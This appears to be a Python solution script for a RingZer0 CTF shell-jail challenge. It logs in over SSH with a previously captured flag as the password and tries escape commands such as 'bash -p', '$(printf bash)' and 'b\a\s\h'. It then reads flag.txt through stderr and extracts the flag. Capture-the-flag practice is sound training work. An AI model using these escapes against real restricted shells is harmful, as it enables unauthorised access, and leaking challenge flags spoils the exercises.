#!/usr/bin/env python3
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10219
USER = "level2"
PASSWORD = "FLAG-U96l4k6m72a051GgE5EN0rA85499172K"


def recv_until(chan, needle=None, seconds=4.0):
    end = time.time() + seconds
    chunks = []
    text = ""
    while time.time() < end:
        while chan.recv_ready():
            part = chan.recv(8192).decode("utf-8", "replace")
            chunks.append(part)
            text += part
            if needle and needle in text:
                return "".join(chunks)
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, cmd, wait_for=None, seconds=3.0):
    chan.send(cmd + "\n")
    return f"\n$ {cmd}\n" + recv_until(chan, wait_for, seconds)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=160, height=50)
    transcript = [recv_until(chan, "Your input:", 5.0)]
    commands = [
        "id",
        "pwd",
        "echo $0",
        "echo $PATH",
        "ls",
        "/bin/ls",
        "cat /home/level2/flag.txt",
        "cat /home/level2/flag.txt >&2",
        "bash",
        "bash -p",
        "sh",
        "/bin/sh",
        "$(printf bash)",
        "b\\a\\s\\h",
    ]
    for cmd in commands:
        transcript.append(send(chan, cmd, wait_for="Your input:", seconds=2.0))
        if "level2@jail-bash" in transcript[-1] or "sh-" in transcript[-1]:
            for inner in [
                "id >&2",
                "pwd >&2",
                "ls -la /home/level2 >&2",
                "xxd /home/level2/flag.txt >&2",
                "cat /home/level2/flag.txt >&2",
            ]:
                transcript.append(send(chan, inner, wait_for="level2@jail-bash", seconds=3.0))
            break
    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    match = re.search(r"FLAG-[0-9A-Za-z]+", text)
    if match:
        print(f"\nLEVEL2_FLAG={match.group(0)}")
        return 0
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
